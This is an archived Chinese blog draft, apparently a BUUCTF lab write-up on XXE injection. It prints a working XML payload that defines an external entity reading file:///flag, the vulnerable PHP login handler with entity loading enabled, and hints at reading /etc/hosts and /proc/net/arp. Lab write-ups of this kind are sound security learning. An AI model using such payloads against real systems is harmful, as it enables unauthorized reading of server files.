---
title: xxe | s1rius' space
author: s1rius
blog_name: s1rius' space
blog_url: https://blog.s1rius.space/
source_url: https://blog.s1rius.space/2022/12/XXE
published_at: '2025-11-03'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- s1rius
- sec
- ctf
- web
- technology
summary: xxe未完结草稿
license: 版权归原作者所有
content_hash: sha256:d58e1e5b78cd4f99e58a4bb0adf458c7b8ef586459e2455c3a9860d8d431929f
---

> **原文标题**：xxe | s1rius' space
> **作者 / 博客**：s1rius（[s1rius' space](https://blog.s1rius.space/)）
> **原文链接**：<https://blog.s1rius.space/2022/12/XXE>
> **发布日期**：2025-11-03 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

S1riusのAI摘要

MiMo-2.6-Flash

这里是S1rius AI，这篇文章讨论了XXE攻击的发现与利用，以及如何通过构造XXE攻击获取敏感信息。文章首先描述了攻击者如何通过输入特定的用户名触发警报，进而深入分析并发现存在XML应用。接着，攻击者演示了如何构造XXE攻击，并提醒在传递POST包时删除注释。最终，攻击者成功获取了flag，尽管系统中存在admin密码，但未能提供更多有效信息。此外，文章还提到了内网渗透的相关内容，并列举了常见的利用SSRF漏洞的攻击手段，如通过修改hosts文件和arp表。

xxe

## XXE

发现输入的 username 被 alert 了
查源码

JavaScript

```js
onclick = "XMLFunction()";
```

![在这里插入图片描述](./images/01.webp)

抓包看 xml 格式

![在这里插入图片描述](./images/02.webp)

回来看控制台
发现 js 的 xml 应用

JavaScript

```js
<script type="text/javascript">
        function XMLFunction(){
            var xml = '' +
                '<?xml version="1.0" encoding="UTF-8"?>' +
            '<root>' +
            ' <username>' + $('#username').val() + '</username>' +
            ' <password>' + $('#password').val() + '</password>' +
            ' </root>';
            var xmlhttp = new XMLHttpRequest();
            xmlhttp.onreadystatechange = function () {
                if(xmlhttp.readyState == 4){
                    console.log(xmlhttp.readyState);
                    console.log(xmlhttp.responseText);
                    alert(xmlhttp.responseText);

                }
            }
            xmlhttp.open("POST","login.php",true);
            xmlhttp.send(xml);
        };
    </script>
```

构造 xxe 攻击

![在这里插入图片描述](./images/03.webp)

这是 post 包`传的时候记得把注释删去`

XML

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root[
<!ENTITY flag SYSTEM "file:///flag"><!--构造实体-->
]>
<root>
<username>&flag;</username><!--输出flag实体-->
<password>2333</password>
</root>
```

flag{6866a844-3788-4a9d-9909-1d9d9943f56f}

![在这里插入图片描述](./images/04.webp)

![在这里插入图片描述](./images/05.webp)

PHP

```php
<?php
/**
* autor: c0ny1
* date: 2018-2-7
*/

$USERNAME = 'admin'; //账号
$PASSWORD = '024b87931a03f738fff6693ce0a78c88'; //密码
$result = null;

libxml_disable_entity_loader(false);
$xmlfile = file_get_contents('php://input');

try{
	$dom = new DOMDocument();
	$dom->loadXML($xmlfile, LIBXML_NOENT | LIBXML_DTDLOAD);
	$creds = simplexml_import_dom($dom);

	$username = $creds->username;
	$password = $creds->password;

	if($username == $USERNAME && $password == $PASSWORD){
		$result = sprintf("<result><code>%d</code><msg>%s</msg></result>",1,$username);
	}else{
		$result = sprintf("<result><code>%d</code><msg>%s</msg></result>",0,$username);
	}
}catch(Exception $e){
	$result = sprintf("<result><code>%d</code><msg>%s</msg></result>",3,$e->getMessage());
}

header('Content-Type: text/html; charset=utf-8');
echo $result;
?>
```

有 admin 密码了也没用
藏内网了，上次比赛 ssrf 题出过

- etc/hosts
- proc/net/arp

  ![在这里插入图片描述](./images/06.webp)

[#web](/tags/web/) [#xxe](/tags/xxe/) [#buuctf](/tags/buuctf/)

**文章作者：** [s1rius](https://blog.s1rius.space)

**本文链接：** <https://blog.s1rius.space/2022/12/XXE/>

**版权声明：**
本博客所有文章除特别声明外，均采用
 [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)
许可协议，转载请注明出处！

打赏支持      复制文章链接
